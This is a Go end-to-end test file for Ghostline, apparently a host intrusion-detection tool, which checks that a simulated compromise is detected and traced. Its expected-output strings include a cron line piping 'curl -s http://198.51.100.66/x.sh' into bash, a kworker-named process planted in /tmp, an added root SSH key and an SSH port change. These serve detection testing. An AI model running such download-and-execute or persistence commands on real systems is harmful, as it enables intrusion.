// Package e2e runs Ghostline end to end. These tests need root and Docker,
// so they only run with GHOSTLINE_E2E=1 (see `make e2e` and the CI workflow).
package e2e

import (
	"bufio"
	"encoding/json"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func bin(t *testing.T) string {
	t.Helper()
	if os.Getenv("GHOSTLINE_E2E") == "" {
		t.Skip("set GHOSTLINE_E2E=1 (needs root; some tests need Docker)")
	}
	p, _ := filepath.Abs("../bin/ghostline")
	if _, err := os.Stat(p); err != nil {
		t.Fatalf("build first: make build (%v)", err)
	}
	return p
}

// TestDemoStory runs e2e/demo-scenario.sh in a container and checks that
// every change is traced to the right cause.
func TestDemoStory(t *testing.T) {
	bin(t)
	if _, err := exec.LookPath("docker"); err != nil {
		t.Skip("docker not installed")
	}
	cmd := exec.Command("bash", "run-demo.sh")
	out, err := cmd.CombinedOutput()
	s := string(out)
	if err != nil {
		t.Fatalf("demo failed: %v\n%s", err, s)
	}
	results := between(s, "== results", "== timeline")
	checks := []struct{ name, want string }{
		{"listener traced to the command that started it", "New listening port: python:http.server listening on tcp/8088 (all interfaces)"},
		{"listener who", "via `python3 -m http.server 8088"},
		{"cron risk", "Cron job downloads and runs code: curl -s http://198.51.100.66/x.sh | bash"},
		{"cron who", "root over SSH from 10.0.0.5 via `mkdir -p /var/spool/cron/crontabs && echo"},
		{"ssh key", "New SSH key: SSH key for root (ssh-ed25519 demo-key@ghostline-test)"},
		{"no human session for the planted cron", "New cron job: cron (root): * * * * * /tmp/.cache/kworker"},
		{"tmp exec", "Process running from /tmp: /tmp/.cache/kworker"},
		{"secret masking", "export API_TOKEN=****"},
		{"header masking", `Authorization: Bearer ****`},
		{"disguise rule", "Disguised process kworker: named like the kernel thread kworker but runs the program /tmp/.cache/kworker"},
	}
	for _, c := range checks {
		if !strings.Contains(s, c.want) {
			t.Errorf("%s: missing %q", c.name, c.want)
		}
	}
	// The baseline section is the server's own shell history, which does hold
	// the secrets; only Ghostline's output before it must be clean.
	report, _, _ := strings.Cut(s, "== baseline-json")
	if strings.Contains(report, "supersecret123") || strings.Contains(report, "abcdef123456") {
		t.Errorf("a secret reached the output")
	}
	planted := lineAfter(results, "New cron job: cron (root): * * * * * /tmp/.cache/kworker")
	if !strings.Contains(planted, "no human session") {
		t.Errorf("planted cron should have no human session, got %q", planted)
	}
	diffs := between(s, "== diffs", "== runbook")
	for _, f := range []string{"/etc/ssh/sshd_config", "/root/.ssh/authorized_keys", "/var/spool/cron/crontabs/root", "/etc/cron.d/sysupdate"} {
		if !strings.Contains(diffs, f) {
			t.Errorf("no diff for %s", f)
		}
	}
	if !strings.Contains(diffs, "via `sed -i 's/^#Port 22/Port 2222/' /etc/ssh/sshd_config`") {
		t.Errorf("sshd_config diff not traced to sed:\n%s", diffs)
	}
	if !strings.Contains(s, "+* * * * * root /tmp/.cache/kworker") {
		t.Errorf("diff body missing")
	}
	ex := between(s, "== explain the disguised process", "== doctor")
	for _, want := range []string{"SUSPICIOUS", "Disguised as a kernel thread", "ls -l /proc/"} {
		if !strings.Contains(ex, want) {
			t.Errorf("explain output missing %q:\n%s", want, ex)
		}
	}
	dl := between(s, "== explain the downloaded tool", "== describe it")
	for _, want := range []string{"Brought onto this server by root over SSH from 10.0.0.5", "urlretrieve('http://127.0.0.1:8088/sync-agent'", "SHA-256: "} {
		if !strings.Contains(dl, want) {
			t.Errorf("origin of the downloaded tool: missing %q:\n%s", want, dl)
		}
	}
	desc := between(s, "== describe it", "== tamper")
	if !strings.Contains(desc, "NORMAL") || !strings.Contains(desc, "Syncs /srv to the backup bucket. Owned by the ops team.") {
		t.Errorf("team description not used:\n%s", desc)
	}
	tamper := between(s, "== tamper", "== what the team's webhook received")
	if !strings.Contains(tamper, "Ghostline's command capture hook was removed from /etc/bash.bashrc") {
		t.Errorf("hook removal not flagged:\n%s", tamper)
	}
	hook := between(s, "== what the team's webhook received", "== doctor")
	for _, want := range []string{"X-Ghostline-Event: alert.approved", "X-Ghostline-Event: alert.rejected", "Ghostline agent is stopping", "hook was removed", `"decided_by": "root (cli)"`, "received heartbeat"} {
		if !strings.Contains(hook, want) {
			t.Errorf("webhook did not receive %q:\n%s", want, hook)
		}
	}
	if strings.Contains(hook, "signature INVALID") {
		t.Errorf("bad webhook signature:\n%s", hook)
	}
	after := between(s, "== approve the web server port", "== explain")
	if !strings.Contains(after, "(rejected,") || !strings.Contains(after, "approved listen:python:http.server:*") {
		t.Errorf("decisions not applied:\n%s", after)
	}
	audit := between(s, "== audit log", "== baseline-json")
	for _, want := range []string{"last anchor the webhook received: ", "audit log intact", "1 anchor(s) match", "audit log BROKEN at entry", "audit verify exit 3", "-- the live log"} {
		if !strings.Contains(audit, want) {
			t.Errorf("audit log section missing %q:\n%s", want, audit)
		}
	}
	// The intact check must come before the tampering, and the doctor must see it.
	if i, j := strings.Index(audit, "audit log intact"), strings.Index(audit, "BROKEN"); i < 0 || j < i {
		t.Errorf("audit order wrong:\n%s", audit)
	}
	if live := audit[strings.Index(audit, "-- the live log"):]; !strings.Contains(live, "audit log intact") {
		t.Errorf("the live log should stay intact:\n%s", live)
	}
	// The independent grader scores the same run against e2e/ground-truth.json.
	f := filepath.Join(t.TempDir(), "demo-trace.txt")
	if err := os.WriteFile(f, out, 0o600); err != nil {
		t.Fatal(err)
	}
	if g, err := exec.Command("go", "run", "./grade", "ground-truth.json", f).CombinedOutput(); err != nil {
		t.Errorf("grader failed: %v\n%s", err, g)
	}
	if t.Failed() {
		t.Logf("full output:\n%s", s)
	}
}

// TestAlertChannels sends `ghostline alert test` through SMTP and a signed
// webhook to `ghostline test-receiver`.
func TestAlertChannels(t *testing.T) {
	g := bin(t)
	httpAddr, smtpAddr := freeAddr(t), freeAddr(t)
	rcv := exec.Command(g, "test-receiver", "--http", httpAddr, "--smtp", smtpAddr, "--secret", "e2e-secret")
	rcv.Env = append(os.Environ(), "NO_COLOR=1")
	stdout, _ := rcv.StdoutPipe()
	if err := rcv.Start(); err != nil {
		t.Fatal(err)
	}
	defer rcv.Process.Kill()
	lines := make(chan string, 1000)
	go func() {
		sc := bufio.NewScanner(stdout)
		for sc.Scan() {
			lines <- sc.Text()
		}
		close(lines)
	}()
	waitPort(t, httpAddr)
	waitPort(t, smtpAddr)

	host, port, _ := net.SplitHostPort(smtpAddr)
	cfg := map[string]any{
		"db":                  filepath.Join(t.TempDir(), "db"),
		"notify_min_severity": "info",
		"smtp":                map[string]any{"host": host, "port": atoi(port), "from": "ghostline@e2e", "to": []string{"ops@e2e"}, "tls": "none"},
		"webhooks":            []map[string]any{{"url": "http://" + httpAddr + "/hook", "secret": "e2e-secret"}},
	}
	cfgPath := filepath.Join(t.TempDir(), "config.json")
	b, _ := json.Marshal(cfg)
	os.WriteFile(cfgPath, b, 0o600)
	cmd := exec.Command(g, "alert", "test")
	cmd.Env = append(os.Environ(), "GHOSTLINE_CONFIG="+cfgPath, "NO_COLOR=1")
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("alert test: %v\n%s", err, out)
	}
	var got []string
	timeout := time.After(5 * time.Second)
	for !(contains(got, "received email") && contains(got, "signature valid")) {
		select {
		case l, ok := <-lines:
			if !ok {
				t.Fatalf("receiver exited: %v", got)
			}
			got = append(got, l)
		case <-timeout:
			t.Fatalf("receiver did not get both alerts:\n%s\nsender:\n%s", strings.Join(got, "\n"), out)
		}
	}
}

// TestInstallWithSystemd installs the service on this machine. CI runs it
// on a throwaway GitHub runner; never run it on a machine you care about.
func TestInstallWithSystemd(t *testing.T) {
	g := bin(t)
	if os.Getenv("GHOSTLINE_E2E_INSTALL") == "" {
		t.Skip("set GHOSTLINE_E2E_INSTALL=1 to install the service on this machine")
	}
	run := func(args ...string) string {
		out, err := exec.Command(args[0], args[1:]...).CombinedOutput()
		if err != nil {
			t.Fatalf("%v: %v\n%s", args, err, out)
		}
		return string(out)
	}
	run(g, "install", "--learn", "5s")
	defer run(g, "uninstall", "--purge")
	if s := strings.TrimSpace(run("systemctl", "is-active", "ghostline")); s != "active" {
		t.Fatalf("service is %s", s)
	}
	waitPort(t, "127.0.0.1:7717")
	time.Sleep(8 * time.Second)
	status := run("/usr/local/bin/ghostline", "status")
	if !strings.Contains(status, "running") {
		t.Errorf("status:\n%s", status)
	}
	out, _ := exec.Command("/usr/local/bin/ghostline", "doctor").CombinedOutput()
	for _, want := range []string{"systemd", "Command capture hook", "eBPF mode"} {
		if !strings.Contains(string(out), want) {
			t.Errorf("doctor missing %q:\n%s", want, out)
		}
	}
	t.Logf("doctor:\n%s", out)
}

func between(s, a, b string) string {
	i := strings.Index(s, a)
	if i < 0 {
		return ""
	}
	s = s[i:]
	if j := strings.Index(s, b); j >= 0 {
		return s[:j]
	}
	return s
}

func lineAfter(s, marker string) string {
	lines := strings.Split(s, "\n")
	for i, l := range lines {
		if strings.Contains(l, marker) && i+1 < len(lines) {
			return lines[i+1]
		}
	}
	return ""
}

func contains(lines []string, sub string) bool {
	for _, l := range lines {
		if strings.Contains(l, sub) {
			return true
		}
	}
	return false
}

func freeAddr(t *testing.T) string {
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer l.Close()
	return l.Addr().String()
}

func waitPort(t *testing.T, addr string) {
	for i := 0; i < 100; i++ {
		if c, err := net.Dial("tcp", addr); err == nil {
			c.Close()
			return
		}
		time.Sleep(50 * time.Millisecond)
	}
	t.Fatalf("%s never opened", addr)
}

func atoi(s string) int {
	var n int
	fmt.Sscanf(s, "%d", &n)
	return n
}
